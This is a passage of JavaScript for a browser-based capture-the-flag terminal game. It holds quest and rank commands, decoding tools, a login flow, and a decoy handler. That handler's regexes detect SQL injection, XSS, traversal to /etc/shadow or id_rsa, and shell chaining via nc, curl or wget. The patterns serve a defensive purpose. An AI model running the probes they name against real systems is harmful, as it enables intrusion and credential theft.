        printLine(`[CVSS v3.1] Base Score: ${base.toFixed(1)} (${sev})  •  Impact: ${impact.toFixed(2)}  •  Exploitability: ${exploitability.toFixed(2)}`, base >= 9 ? 'crit' : (base >= 7 ? 'warn' : 'ok'));
        return true;
      }
      if (cmd === 'world-preview' || cmd === 'world-teaser' || cmd === 'teaser') {
        playHudSfx('tty-exec');
        const fullOk = isFullWorldAuthorized();
        printLine('====================================================================', 'dim');
        printLine('🌍 WHAT AWAITS INSIDE "WORLD" — REAL-TIME GLOBAL CYBER INTELLIGENCE GLOBE', 'ok');
        printLine('  1. LIVE CYBER WARFARE & ATTACKS  : Real-time SANS ISC DShield, Abuse.ch Feodo C2,', 'sys');
        printLine('                                     CIRCL RansomLook groups & DeFiLlama hacks (0% fake!).', 'sys');
        printLine('  2. LIVE ATTACKED WEBSITES & SITES: Real active ransomware disclosures, live target', 'sys');
        printLine('                                     checker, passive IP/ASN/RDAP/Shodan OSINT drawer.', 'sys');
        printLine('  3. CYBER ARCHIVE & DOCS          : Real historical breach lessons + plain-English', 'sys');
        printLine('                                     "What Happened & How To Defend" security briefings.', 'sys');
        printLine('  4. REAL EARTH, ORBITAL & CAMERAS : Live ISS/CelesTrak satellites, USGS earthquakes,', 'sys');
        printLine('                                     NASA EONET hazards & public global traffic webcams.', 'sys');
        printLine(
          fullOk
            ? '★ STATUS: FULL UNRESTRICTED WORLD ACCESS UNLOCKED! Type "world" or click WORLD tab now! ★'
            : `🔒 UNLOCK PATH: Reach Rank 3 for WORLD Preview — Conquer ALL ${CTF_QUEST_CHAIN.length}/${CTF_QUEST_CHAIN.length} Quests (Rank 9) for FULL UNRESTRICTED WORLD!`,
          fullOk ? 'ok' : 'access'
        );
        printLine('====================================================================', 'dim');
        return true;
      }
      if (cmd === 'profile' || cmd === 'dossier' || cmd === 'myprofile' || cmd === 'finished' || cmd === 'solved') {
        playHudSfx('tty-exec');
        const tc = getTierSolvedCounts();
        const tt = CTF_TIER_TOTALS;
        const pct = Math.round((ctfQuestState.solvedQuests.length / Math.max(1, CTF_QUEST_CHAIN.length)) * 100);
        const curDef = CTF_RANK_DEFS[ctfQuestState.rank] || CTF_RANK_DEFS[0];
        printLine(`=== [CHALLENGER PROFILE // ${ctfQuestState.callsign}] ===`, 'ok');
        printLine(`CAREER RANK : ${curDef.title}`, 'access');
        printLine(`PROGRESS    : ${ctfQuestState.solvedQuests.length}/${CTF_QUEST_CHAIN.length} Finished (${pct}%) • ${ctfQuestState.xp.toLocaleString()}/${CTF_TOTAL_XP_POOL.toLocaleString()} XP`, 'sys');
        printLine(`TIER MATRIX : EASY ${tc.easy}/${tt.easy} | NORMAL ${tc.normal}/${tt.normal} | HARD ${tc.hard}/${tt.hard} | ELITE ${tc.elite}/${tt.elite}`, 'sys');
        printLine(`CYBER RANGE : ${CTF_RANGE_BOXES.filter((b) => ctfQuestState.rank >= b.reqRank).length}/5 Virtual Lab Machines Unlocked ("boxes")`, 'ok');
        printLine(`WORLD ACCESS: ${isFullWorldAuthorized() ? '★ FULL UNRESTRICTED WORLD UNLOCKED ★' : (ctfQuestState.rank >= 3 ? 'VISITOR PREVIEW (Complete 150/150 for FULL WORLD)' : 'SEALED (Run "world-preview" to see what awaits!)')}`, isFullWorldAuthorized() ? 'ok' : 'warn');
        if (typeof openCtfProfileModal === 'function') openCtfProfileModal();
        return true;
      }
      if (cmd === 'leaderboard' || cmd === 'ranks' || cmd === 'challengers') {
        playHudSfx('tty-exec');
        printLine('[🏆 GLOBAL RANKS] Opening live Challengers Ranks & Profiles Dashboard...', 'ok');
        if (typeof openCtfLeaderboardModal === 'function') openCtfLeaderboardModal();
        return true;
      }
      if (cmd === 'rank' || cmd === 'score' || cmd === 'progress') {
        playHudSfx('tty-exec');
        const tc = getTierSolvedCounts();
        const tt = CTF_TIER_TOTALS;
        const curDef = CTF_RANK_DEFS[ctfQuestState.rank] || CTF_RANK_DEFS[0];
        const nextDef = CTF_RANK_DEFS[ctfQuestState.rank + 1] || null;
        printLine(`CLEARANCE : ${curDef.title}`, 'ok');
        printLine(`SCORE XP  : ${ctfQuestState.xp.toLocaleString()} / ${CTF_TOTAL_XP_POOL.toLocaleString()} XP  •  Solved: ${ctfQuestState.solvedQuests.length}/${CTF_QUEST_CHAIN.length}`, 'sys');
        printLine(`TIERS     : EASY ${tc.easy}/${tt.easy} • NORMAL ${tc.normal}/${tt.normal} • HARD ${tc.hard}/${tt.hard} • ELITE ${tc.elite}/${tt.elite}`, 'sys');
        printLine(`UNLOCKED  : ${curDef.unlock}`, 'ok');
        if (nextDef) {
          const needQ = Math.max(0, nextDef.minSolved - ctfQuestState.solvedQuests.length);
          const needXp = Math.max(0, nextDef.minXp - ctfQuestState.xp);
          printLine(`NEXT RANK : ${nextDef.title} — needs ${needQ} more solves & ${needXp} more XP -> Unlocks: ${nextDef.unlock}`, 'warn');
        } else {
          printLine(`★ CISO GRANDMASTER ACHIEVED — All ${CTF_QUEST_CHAIN.length} Big Arena Challenges Conquered! FULL WORLD UNLOCKED — type "world"! ★`, 'ok');
        }
        return true;
      }
      if (cmd === 'tools' || cmd === 'toolkit') {
        playHudSfx('tty-exec');
        printLine('BUILT-IN SANDBOXED BIG ARENA TOOLKIT (21 LOCAL IN-BROWSER TOOLS):', 'ok');
        printLine('  boxes | scan <box> | bounties          — 5 Virtual Cyber-Range Machines & 15 Bounty Cases', 'access');
        printLine('  cvss <AV:N/AC:L/...> | profile         — Live CVSS v3.1 Base Score Calculator & Career Dossier', 'access');
        printLine('  world-preview                          — Preview Live Cyber Attacks & Global Intel inside WORLD', 'ok');
        printLine('  ls / cat <file> / grep <pat> <file>    — Inspect 14 virtual lab & forensic evidence files', 'sys');
        printLine('  b64dec <str>    | b64enc <str>         — Base64 decode & encode', 'sys');
        printLine('  hex2txt <hex>   | txt2hex <str>        — Hexadecimal <-> ASCII converter', 'sys');
        printLine('  xor <0xKEY> <hex-bytes>                — Single-byte XOR keystream decryptor', 'sys');
        printLine('  rot13 <str>     | caesar <n> <str>     — ROT13 & custom Caesar shift', 'sys');
        printLine('  atbash <str>    | rev <str>            — Atbash mirror (A<->Z) & string reverse', 'sys');
        printLine('  bin2txt <bits>  | urldec <str>         — 8-bit Binary & URL percent decoder', 'sys');
        printLine('  jwtdec <jwt>    | hash <text>          — JWT payload inspector & SHA-256 hash', 'sys');
        printLine('  cidr <ip/mask>  | chmod <octal>        — IPv4 CIDR subnet & Linux SUID analyzer', 'sys');
        printLine(`  quests | hop <1-${CTF_QUEST_CHAIN.length}> | flag <ans> | rank — Conquer all ${CTF_QUEST_CHAIN.length} quests to unlock FULL WORLD!`, 'ok');
        return true;
      }
      if (cmd === 'ls' || cmd === 'dir' || cmd === 'll') {
        playHudSfx('tty-exec');
        reportTerminalProbe(cleaned, 'CTF_SANDBOX_RECON');
        printLine('SANDBOX ARTIFACTS (/labyrinth/evidence — Virtual CTF Quest Files):', 'ok');
        Object.keys(CTF_SANDBOX_FILES).forEach((fn) => {
          const lockedTag = (fn === 'auth_jwt.tok' && ctfQuestState.rank < 2) || (fn === 'apex_shard.enc' && ctfQuestState.rank < 3)
            ? '  [ELEVATE RANK TO INSPECT]'
            : '';
          printLine(`  -r--r--r--  ctf  ${fn.padEnd(18)}${lockedTag}`, lockedTag ? 'warn' : 'sys');
        });
        printLine('Tip: Read any file with "cat <filename>", e.g. "cat briefing.txt" or "cat signal_01.hex".', 'dim');
        return true;
      }
      if (cmd === 'cat' || cmd === 'inspect' || cmd === 'type' || cmd === 'strings') {
        const fn = restArgs.replace(/^.*\//, '').trim().toLowerCase();
        if (!fn) {
          printLine('[USAGE] cat <filename> — run "ls" to list available CTF evidence files.', 'warn');
          return true;
        }
        if (!CTF_SANDBOX_FILES[fn]) {
          return false;
        }
        if ((fn === 'auth_jwt.tok' && ctfQuestState.rank < 2) || (fn === 'apex_shard.enc' && ctfQuestState.rank < 3)) {
          playHudSfx('tty-deny');
          printLine(`[SEALED ARTIFACT] "${fn}" requires higher CTF Rank (Current: Rank ${ctfQuestState.rank}). Clear earlier quests ("quests") to unlock!`, 'warn');
          return true;
        }
        playHudSfx('tty-exec');
        reportTerminalProbe(cleaned, 'CTF_ARTIFACT_READ');
        printLine(`--- [${fn}] ---`, 'ok');
        CTF_SANDBOX_FILES[fn].forEach((l) => printLine(l, 'sys'));
        return true;
      }
      if (cmd === 'grep') {
        const m = restArgs.match(/^(\S+)\s+(\S+)$/);
        if (!m) { printLine('[USAGE] grep <keyword> <filename>', 'warn'); return true; }
        const pat = m[1].toLowerCase();
        const fn = m[2].replace(/^.*\//, '').toLowerCase();
        const lines = CTF_SANDBOX_FILES[fn];
        if (!lines) { printLine(`[GREP] Virtual file "${fn}" not found. Run "ls".`, 'warn'); return true; }
        const hits = lines.filter((l) => l.toLowerCase().includes(pat));
        playHudSfx('tty-exec');
        if (!hits.length) printLine(`[GREP] 0 matches for "${pat}" in ${fn}.`, 'dim');
        else hits.forEach((h) => printLine(`${fn}: ${h}`, 'ok'));
        return true;
      }
      if (cmd === 'b64dec' || cmd === 'base64d') {
        if (!restArgs) { printLine('[USAGE] b64dec <base64-string>', 'warn'); return true; }
        try {
          const norm = restArgs.replace(/-/g, '+').replace(/_/g, '/').replace(/\s+/g, '');
          const pad = norm.length % 4 ? norm + '='.repeat(4 - (norm.length % 4)) : norm;
          printLine(`[B64DEC] ${global.atob(pad)}`, 'ok');
        } catch (_e) { printLine('[B64DEC] Invalid Base64 input.', 'warn'); }
        playHudSfx('tty-exec');
        return true;
      }
      if (cmd === 'b64enc') {
        if (!restArgs) { printLine('[USAGE] b64enc <text>', 'warn'); return true; }
        try { printLine(`[B64ENC] ${global.btoa(restArgs)}`, 'ok'); } catch (_e) { printLine('[B64ENC] ASCII input required.', 'warn'); }
        playHudSfx('tty-exec');
        return true;
      }
      if (cmd === 'hex2txt' || cmd === 'unhex') {
        const cleanHex = restArgs.replace(/0x/gi, '').replace(/[^0-9a-f]/gi, '');
        if (cleanHex.length < 2 || cleanHex.length % 2 !== 0) {
          printLine('[USAGE] hex2txt <hex bytes> (e.g. hex2txt 55 45 68 42)', 'warn'); return true;
        }
        let out = '';
        for (let i = 0; i < cleanHex.length; i += 2) out += String.fromCharCode(parseInt(cleanHex.slice(i, i + 2), 16));
        playHudSfx('tty-exec');
        printLine(`[HEX2TXT] ${out}`, 'ok');
        return true;
      }
      if (cmd === 'txt2hex') {
        if (!restArgs) { printLine('[USAGE] txt2hex <text>', 'warn'); return true; }
        const out = [...restArgs].map((c) => c.charCodeAt(0).toString(16).padStart(2, '0')).join(' ');
        playHudSfx('tty-exec');
        printLine(`[TXT2HEX] ${out}`, 'ok');
        return true;
      }
      if (cmd === 'xor') {
        const partsX = restArgs.trim().split(/\s+/);
        if (partsX.length < 2) { printLine('[USAGE] xor <0xKEY> <hex bytes> (e.g. xor 0x2A 79 62 6b 6e 65 7d)', 'warn'); return true; }
        const key = parseInt(partsX[0], 16);
        if (!Number.isFinite(key)) { printLine('[XOR] Invalid hex key (example: 0x2A or 0x3F).', 'warn'); return true; }
        const bytesHex = partsX.slice(1).join('').replace(/0x/gi, '').replace(/[^0-9a-f]/gi, '');
        if (bytesHex.length < 2 || bytesHex.length % 2 !== 0) { printLine('[XOR] Supply valid hex bytes after key.', 'warn'); return true; }
        let out = '';
        for (let i = 0; i < bytesHex.length; i += 2) out += String.fromCharCode(parseInt(bytesHex.slice(i, i + 2), 16) ^ (key & 0xff));
        playHudSfx('tty-exec');
        printLine(`[XOR 0x${(key & 0xff).toString(16).toUpperCase()}] ${out}`, 'ok');
        return true;
      }
      if (cmd === 'rot13' || cmd === 'caesar') {
        let shift = 13;
        let textIn = restArgs;
        if (cmd === 'caesar') {
          const m = restArgs.match(/^(-?\d+)\s+([\s\S]+)$/);
          if (!m) { printLine('[USAGE] caesar <shift> <text> (e.g. caesar -7 ZLUPAULS)', 'warn'); return true; }
          shift = Number(m[1]);
          textIn = m[2];
        }
        if (!textIn) { printLine('[USAGE] rot13 <text>', 'warn'); return true; }
        const normShift = ((shift % 26) + 26) % 26;
        const out = textIn.replace(/[a-zA-Z]/g, (c) => {
          const base = c <= 'Z' ? 65 : 97;
          return String.fromCharCode(((c.charCodeAt(0) - base + normShift) % 26) + base);
        });
        playHudSfx('tty-exec');
        printLine(`[${cmd.toUpperCase()} ${shift >= 0 ? `+${shift}` : shift}] ${out}`, 'ok');
        return true;
      }
      if (cmd === 'atbash') {
        if (!restArgs) { printLine('[USAGE] atbash <text>', 'warn'); return true; }
        const out = restArgs.replace(/[a-zA-Z]/g, (c) => {
          const base = c <= 'Z' ? 65 : 97;
          return String.fromCharCode(base + (25 - (c.charCodeAt(0) - base)));
        });
        playHudSfx('tty-exec');
        printLine(`[ATBASH] ${out}`, 'ok');
        return true;
      }
      if (cmd === 'rev' || cmd === 'reverse') {
        if (!restArgs) { printLine('[USAGE] rev <text>', 'warn'); return true; }
        playHudSfx('tty-exec');
        printLine(`[REV] ${[...restArgs].reverse().join('')}`, 'ok');
        return true;
      }
      if (cmd === 'urldec') {
        if (!restArgs) { printLine('[USAGE] urldec <%XX string>', 'warn'); return true; }
        try { printLine(`[URLDEC] ${decodeURIComponent(restArgs)}`, 'ok'); } catch (_e) { printLine('[URLDEC] Malformed percent-encoding.', 'warn'); }
        playHudSfx('tty-exec');
        return true;
      }
      if (cmd === 'bin2txt') {
        const octets = restArgs.trim().split(/\s+/).filter((b) => /^[01]{8}$/.test(b));
        if (!octets.length) { printLine('[USAGE] bin2txt <8-bit binary octets> (e.g. bin2txt 01010110 01001111)', 'warn'); return true; }
        playHudSfx('tty-exec');
        printLine(`[BIN2TXT] ${octets.map((b) => String.fromCharCode(parseInt(b, 2))).join('')}`, 'ok');
        return true;
      }
      if (cmd === 'jwtdec') {
        const segs = restArgs.trim().split('.');
        if (segs.length < 2) { printLine('[USAGE] jwtdec <header.payload.sig>', 'warn'); return true; }
        const decSeg = (seg) => {
          const b = seg.replace(/-/g, '+').replace(/_/g, '/');
          const p = b.length % 4 ? b + '='.repeat(4 - (b.length % 4)) : b;
          return global.atob(p);
        };
        try {
          playHudSfx('tty-exec');
          printLine(`[JWT HEADER ] ${decSeg(segs[0])}`, 'sys');
          printLine(`[JWT PAYLOAD] ${decSeg(segs[1])}`, 'ok');
        } catch (_e) { printLine('[JWTDEC] Invalid JWT Base64URL segment.', 'warn'); }
        return true;
      }
      if (cmd === 'cidr') {
        const m = restArgs.trim().match(/^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})\/(\d{1,2})$/);
        if (!m) { printLine('[USAGE] cidr <ipv4/prefix> (e.g. cidr 192.168.40.64/26)', 'warn'); return true; }
        const octs = [Number(m[1]), Number(m[2]), Number(m[3]), Number(m[4])];
        const prefix = Number(m[5]);
        if (octs.some((o) => o > 255) || prefix < 0 || prefix > 32) { printLine('[CIDR] Out-of-range IPv4 or prefix.', 'warn'); return true; }
        const ipInt = (((octs[0] << 24) >>> 0) | (octs[1] << 16) | (octs[2] << 8) | octs[3]) >>> 0;
        const maskInt = prefix === 0 ? 0 : ((0xffffffff << (32 - prefix)) >>> 0);
        const netInt = (ipInt & maskInt) >>> 0;
        const bcastInt = (netInt | (~maskInt >>> 0)) >>> 0;
        const toIp = (n) => `${(n >>> 24) & 255}.${(n >>> 16) & 255}.${(n >>> 8) & 255}.${n & 255}`;
        const total = Math.pow(2, 32 - prefix);
        const usable = prefix >= 31 ? total : Math.max(0, total - 2);
        playHudSfx('tty-exec');
        printLine(`[CIDR ${restArgs.trim()}] Network: ${toIp(netInt)} | Broadcast: ${toIp(bcastInt)} | Mask: ${toIp(maskInt)} | Usable Hosts: ${usable}`, 'ok');
        return true;
      }
      if (cmd === 'chmod') {
        const rawOct = restArgs.trim();
        if (!/^[0-7]{3,4}$/.test(rawOct)) { printLine('[USAGE] chmod <3-or-4-digit octal> (e.g. chmod 4755)', 'warn'); return true; }
        const pad4 = rawOct.length === 3 ? `0${rawOct}` : rawOct;
        const sp = Number(pad4[0]);
        const tri = (d, sBit, sChar) => {
          const r = (d & 4) ? 'r' : '-';
          const w = (d & 2) ? 'w' : '-';
          const x = (d & 1) ? 'x' : '-';
          if (!sBit) return r + w + x;
          return r + w + (x === 'x' ? sChar : sChar.toUpperCase());
        };
        const sym = `-${tri(Number(pad4[1]), sp & 4, 's')}${tri(Number(pad4[2]), sp & 2, 's')}${tri(Number(pad4[3]), sp & 1, 't')}`;
        const flags = [sp & 4 ? 'SUID' : '', sp & 2 ? 'SGID' : '', sp & 1 ? 'STICKY' : ''].filter(Boolean).join(', ') || 'Standard';
        playHudSfx('tty-exec');
        printLine(`[CHMOD ${pad4}] Symbolic: ${sym}  |  Special Bits: ${flags}`, 'ok');
        return true;
      }
      if (cmd === 'hash' || cmd === 'sha256') {
        if (!restArgs) { printLine('[USAGE] hash <text>', 'warn'); return true; }
        playHudSfx('tty-exec');
        SEC.sha256Hex(restArgs).then((hex) => printLine(`[SHA-256] ${hex}`, 'ok'));
        return true;
      }
      return false;
    }

    function printActiveCtfChallenge() {
      const ch = getActiveCtfChallenge();
      const layerNames = ['CRYPTO & MULTI-ENCODING', 'NETWORK & WEB FORENSICS', 'KERNEL, BINARY & DFIR'];
      const layerLabel = layerNames[ctfStageIdx] || 'SECURITY VERIFICATION';
      const bar = `[${'█'.repeat(ctfStageIdx)}${'░'.repeat(3 - ctfStageIdx)}] LAYER ${ctfStageIdx + 1}/3`;
      printLine('====================================================================', 'dim');
      printLine(`[LABYRINTH CTF // ${bar} :: ${layerLabel}]`, 'ok');
      printLine(`MODULE : ${ch.id} — ${ch.topic}`, 'access');
      printLine(`TASK   : ${ch.prompt}`, 'sys');
      printLine('TOOLS  : Built-in decoders available ("tools" | "quests" | "ls") • Submit: "verify <answer>" • 1 nudge: "hint"', 'dim');
      printLine('WARNING: Clear all 3 layers (or Quests OP-01..OP-03) to unlock Sector Mirage — and keep climbing to Rank 5!', 'warn');
      printLine('====================================================================', 'dim');
      if (typeof syncCtfMultiHudSeals === 'function') syncCtfMultiHudSeals();
    }

    function renderEnigmaticDecoyResponse(cleaned, cmd, low) {
      // Tease hackers & curious minds purely in-world (ZERO backend, admin, or credential disclosure!)
      if (/('\s*(or|and)\s*['\d]|union\s+select|select\s+.+\s+from|drop\s+table|sleep\s*\(|information_schema|--\s*$|\bor\s+1\s*=\s*1\b)/i.test(cleaned)) {
        printLine('[SQLi SIGNATURE CAPTURED // OWASP A03] Bold query injection — but this labyrinth gate speaks ciphers, not tables.', 'warn');
        printLine('[FS-LABYRINTH] Real operators analyze artifacts instead of pasting payloads. Type "quests" or "ls" to begin OP-01.', 'sys');
        return true;
      }
      if (/(<script\b|javascript:|onerror\s*=|onload\s*=|document\.cookie|alert\s*\(|eval\s*\(|<svg\b|<img\s+[^>]*src=|__proto__)/i.test(cleaned)) {
        printLine('[XSS / SCRIPT PROBE DEFLECTED] Strict sandbox policy absorbed that script tag harmlessly.', 'warn');
        printLine('[FS-LABYRINTH] Ready for a real analytical puzzle? Type "quests" or "challenge".', 'sys');
        return true;
      }
      if (/(\.\.[\\/]|\/etc\/passwd|\/etc\/shadow|\.env\b|\.git[\\/]|\.vault|id_rsa|win\.ini)/i.test(cleaned)) {
        printLine('mirage:x:0:0:LABYRINTH_SENTINEL:/sealed/sector-09:/bin/false', 'dim');
        printLine('cipher:x:999:999:TRY_THE_REAL_QUESTS:/labyrinth/evidence:/sbin/nologin', 'dim');
        printLine('[DECOY SHADOW SERVED] Clever traversal attempt — real clues live inside "ls" virtual CTF artifacts. Try "cat briefing.txt".', 'warn');
        return true;
      }
      if (/([;&|`]\s*(cat|ls|id|whoami|uname|bash|sh|nc|curl|wget|python|powershell|cmd)\b|\$\([^)]+\)|\/bin\/(ba)?sh|reverse\s*shell)/i.test(cleaned)) {
        printLine('[SHELL CHAIN CONTAINED] Command chaining deflected inside the sealed CTF sandbox.', 'warn');
        printLine('[FS-LABYRINTH] Prove your skills legally through the 5-Quest Campaign: type "quests" or "tools".', 'sys');
        return true;
      }
      if (/^(myip|ifconfig|ip\s+a|ip\s+addr|ipconfig)\b/i.test(low)) {
        const knownIps = getKnownLiveVisitorIps();
        const liveIpTxt = knownIps[0] || (ctfVisitorNet && ctfVisitorNet.ip) || 'Resolving...';
        printLine(`eth0 // ACTIVE SESSION ENDPOINT: inet ${liveIpTxt} (${(ctfVisitorNet && ctfVisitorNet.loc) || 'Global Node'})`, 'ok');
        printLine(`CALLSIGN // ${ctfQuestState.callsign} • NODE LOCK: 1-IP & HARDWARE MACHINE ID ACTIVE`, 'sys');
        return true;
      }
      if (/^(whoami|id|uname|hostname|pwd|ps|netstat|ss|env|printenv|set)\b/i.test(low)) {
        const knownIps = getKnownLiveVisitorIps();
        printLine(`NODE     : PH-MIRAGE-09 // FS-OS CTF LABYRINTH (${CTF_RANKS[ctfQuestState.rank] || CTF_RANKS[0]})`, 'sys');
        printLine(`IDENTITY : uid=1000(${ctfQuestState.callsign}) endpoint=${knownIps[0] || 'resolving'} xp=${ctfQuestState.xp} quests=${ctfQuestState.solvedQuests.length}/${CTF_QUEST_CHAIN.length}`, 'dim');
        printLine('[RECON RECORDED] Want to elevate your clearance rank? Type "quests", "ls", "myip", or "challenge".', 'warn');
        return true;
      }
      if (/^(nmap|nikto|sqlmap|gobuster|ffuf|hydra|john|hashcat|metasploit|burp|zap|curl|wget|ssh|scan|probe)\b/i.test(low)) {
        printLine(`[ACTIVE PROBE // ${cmd.toUpperCase()}] Scanning a sealed CTF labyrinth? 0 open sockets — 5 progressive quest seals detected.`, 'warn');
        printLine('[FS-LABYRINTH] Automated scanners can\'t clear this arena — only your mind can. Type "quests" or "tools".', 'sys');
        return true;
      }
      if (/(\bsudo\b|\bsu\b|\broot\b|\badmin\b|\boverride\b|\bbackdoor\b|\bexploit\b|\bdecrypt\b|\bvault\b|\bsecret\b|\bkeys?\b|\bbypass\b)/i.test(low)) {
        printLine('[MIRAGE SEAL // ELEVATION DENIED] Privilege shortcuts are sealed. Earn Rank 1 -> Rank 5 through real CTF skill!', 'warn');
        printLine('[FS-LABYRINTH] Type "quests" to inspect your active operation, or "ls" to examine virtual evidence files.', 'sys');
        return true;
      }
      return false;
    }

    function grantVisitorClearance(sourceLabel, viaCtf = false) {
      playHudSfx('tty-auth-ok');
      setTerminalRole('user');
      if (viaCtf && !ctfQuestState.terminalUserVerified) {
        ctfQuestState.terminalUserVerified = true;
        ctfQuestState.terminalAuthMethod = 'ctf-rank3';
        saveCtfQuestState();
      }
      syncTerminalLockUi();
      syncCtfLeaderboardProfile();
      const lines = [
        [`[PAM] ${sourceLabel} .... [ OK ]`, 'sys'],
        ...(viaCtf
          ? [
              ['[LABYRINTH] 3/3 SECURITY SEALS BREACHED — FIRST VEIL LIFTED.', 'ok'],
              ['[MYSTERY] Welcome to SECTOR MIRAGE (Observation Clearance). Warning: Inner Sectors 04-09 & Core Vault remain cryptographically sealed beyond Layer-Omega...', 'warn']
            ]
          : []),
        ['[V-DISPLAY] CyberDeckOS Virtual Display ............... [ UNLOCKED ]', 'ok'],
        ['[WORLD] GOD\'S EYE 3D Earth (Sector Mirage View) ....... [ UNLOCKED ]', 'ok'],
        ['[MODULES] Active: CyberBrowser v3.5, Cyber Anonymous Mode, My Leak Check, Public Live CCTV Matrix, 3D Orbital Earth & GPS Nav.', 'sys'],
        ['[NEXT QUEST] Sectors 04-09 remain sealed. Type "quests" to continue elevating toward RANK 5 // LABYRINTH MASTER!', 'warn'],
        ['[TIP] Launching V-DISPLAY now — or run "quests", "tools", "vdisplay", "cctv", "anon", "browser", "world"...', 'ok']
      ];
      streamLines(lines, 40, () => {
        toggleVirtualDisplay(true, true, false);
      });
    }

    function playBootBanner() {
      if (bootPlayed) return;
      bootPlayed = true;
      playHudSfx('tty-boot');
      streamLines([
        [`FuturisticSoftwares :: FS-OS // TERMINALDECK ${CTF_QUEST_CHAIN.length}-QUEST BIG ARENA REV 5.0`, 'ok'],
        [`Operator: Team White Hat // ${CTF_QUEST_CHAIN.length} Original Quests • 5 Cyber-Range Boxes • 15 Bounty Cases • 21 Tools`, 'sys'],
        [`> Conquer ALL ${CTF_QUEST_CHAIN.length} challenges (Rank 9 CISO Grandmaster) to unlock FULL UNRESTRICTED WORLD Global Cyber-Intel!`, 'access'],
        [`Type "quests", "boxes", "bounties", "world-preview", "hop <1-${CTF_QUEST_CHAIN.length}>", or "tools" to begin.`, 'dim']
      ], 95);
    }

    function getActiveProjects() {
      if (Array.isArray(CMS.niches)) return CMS.niches;
      return global.FS_PROJECTS || [];
    }

    const VIRTUAL_FILES = {
      'README.md': [
        '# FUTURISTICSOFTWARES // FS-OS AGENTIC CYBERDECK REV 3.0',
        'Operator : Team White Hat | Founder & Owner : Cabin Castle (WhiteHatDev)',
        'Security : Zero-Trust Localhost Bridge, Strict CSP, AES-256-GCM Guard',
        'Modules  : Dual-Pane Telemetry Deck, Host PowerShell/CMD Bridge, Real Directory Explorer'
      ],
      'manifest.txt': [
        'KERNEL   : FS-OS 6.8.12-whitehat-x86_64 #1 SMP PREEMPT_DYNAMIC',
        'BRIDGE   : Localhost-Only Admin Vault Session + CSRF Protected Host Exec',
        'FEEDS    : SANS DShield, Feodo C2, PhishStats, Ransomware.live, HIBP, CISA KEV, CelesTrak'
      ],
      'security.conf': [
        'CSP_SCRIPT_SRC = \'self\'',
        'HOST_DECK_SCOPE = LOOPBACK_127_ONLY + ADMIN_VAULT_2FA',
        'ZERO_LEAK_AUDIT = ENFORCED'
      ],
      'status.log': [
        '[OK] holo-engine.js      — 3D Earth + 322 live CelesTrak satellites online',
        '[OK] world-ops.js        — God\'s Eye OSINT + JPL J2000 Solar System active',
        '[OK] hud-shell.js        — Dual-Pane Agentic Cyberdeck Terminal ready'
      ]
    };

    inputEl.addEventListener('keydown', (e) => {
      if (e.key === 'ArrowUp') {
        if (cmdHistory.length) {
          e.preventDefault();
          historyIdx = Math.max(0, historyIdx === -1 ? cmdHistory.length - 1 : historyIdx - 1);
          inputEl.value = cmdHistory[historyIdx];
        }
        return;
      }
      if (e.key === 'ArrowDown') {
        if (cmdHistory.length && historyIdx !== -1) {
          e.preventDefault();
          if (historyIdx < cmdHistory.length - 1) {
            historyIdx += 1;
            inputEl.value = cmdHistory[historyIdx];
          } else {
            historyIdx = -1;
            inputEl.value = '';
          }
        }
        return;
      }
      if (e.key === 'Tab' && terminalUnlocked) {
        e.preventDefault();
        const cur = inputEl.value.trim().toLowerCase();
        if (!cur) return;
        const match = UNLOCKED_AUTOCOMPLETE.find((c) => c.startsWith(cur));
        if (match) {
          inputEl.value = match;
          playHudSfx('tty-key');
        }
        return;
      }
      if (e.key.length === 1 || e.key === 'Backspace') {
        playHudSfx('tty-key');
      }
    });

    async function executeCommand(rawCmd) {
      const cleaned = SEC.sanitizeText(rawCmd, 280);
      if (!cleaned) return;

      const normalized = cleaned.toLowerCase().replace(/\s+/g, ' ').trim();

      // Two-Tier Role Gate: Sealed Admin Gate + Dynamic 2-Stage Personal Operator Login (login users <your-live-ip|registered-name>)
      if (normalized === 'login' || normalized.startsWith('login ')) {
        printLine(`${promptPrefixEl.textContent} ********`, 'user');
        const matchedRole = await verifyTerminalRole(normalized);

        // 1. Sealed Developer/Admin Credential (SHA-256 verified — ZERO public hints!)
        if (matchedRole === 'admin') {
          reportTerminalProbe('[ADMIN CLEARANCE VERIFIED — MASKED]', 'ADMIN_UNLOCKED');
          ctfQuestState.terminalUserVerified = true;
          ctfQuestState.terminalAuthMethod = 'admin';
          saveCtfQuestState();
          if (terminalUnlocked) {
            playHudSfx('tty-exec');
            setCompanionOpen(true);
            printLine('[TTY0] Admin Cyberdeck & WORLD OSINT session is already active.', 'ok');
            return;
          }
          playHudSfx('tty-auth-ok');
          terminalUnlocked = true;
          setTerminalRole('admin');
          syncTerminalLockUi();
          streamLines([
            ['[PAM] Verifying operator cyberdeck token ............. [ OK ]', 'sys'],
            ['[WORLD] God\'s Eye 3D Earth & Full Cyber OSINT ......... [ ADMIN UNLOCKED ]', 'ok'],
            ['[HUD] Spawning Full-Screen 5-Panel Cyberdeck OS ...... [ OK ]', 'sys'],
            ['[SYS] Probing localhost Admin Vault & PowerShell 7 ... [ OK ]', 'sys'],
            ['[TTY] Welcome, Team White Hat — Full Developer/Admin Clearance Active.', 'ok']
          ], 50, () => {
            introPlayedThisPage = true;
            playCyberdeckIntro(async () => {
              setCompanionOpen(true, 'shell');
              const linked = await checkHostVaultSession(false);
              if (isLocalHostOrigin() && !linked) {
                hostAuthState.showAuthBox = true;
                renderCompanionBody();
              }
              runDeckUpdate(true);
            }, true);
          });
          return;
        }

        // 2. Stage 1 Shared Guest Handshake ("login users fs") -> Challenges user to bind THEIR OWN live IP or verified personal handle!
        if (matchedRole === 'user' || normalized === 'login users') {
          stage1GuestHandshakeDone = true;
          reportTerminalProbe(cleaned, 'STAGE1_GUEST_HANDSHAKE');
          playHudSfx('tty-exec');
          streamLines([
            ['[FS-AUTH // STAGE 1 HANDSHAKE ACCEPTED] Shared guest gateway acknowledged.', 'ok'],
            ['[STAGE 2 // PERSONAL NODE BINDING REQUIRED] Generic shared tokens cannot unlock Terminal User clearance or Wall of Fame admission!', 'warn'],
            ['[CHALLENGE] Re-authenticate by replacing the generic suffix with YOUR OWN live session endpoint IP address (or your unique registered challenger name).', 'sys'],
            ['[RECON TIP] Use Linux network recon commands ("myip", "ifconfig", "whoami") or check your live node telemetry to identify your own bound endpoint.', 'dim']
          ], 45);
          return;
        }

        // 3. Stage 2 Dynamic Personal User Login: "login users <your-real-live-IP | your-submitted-username>"
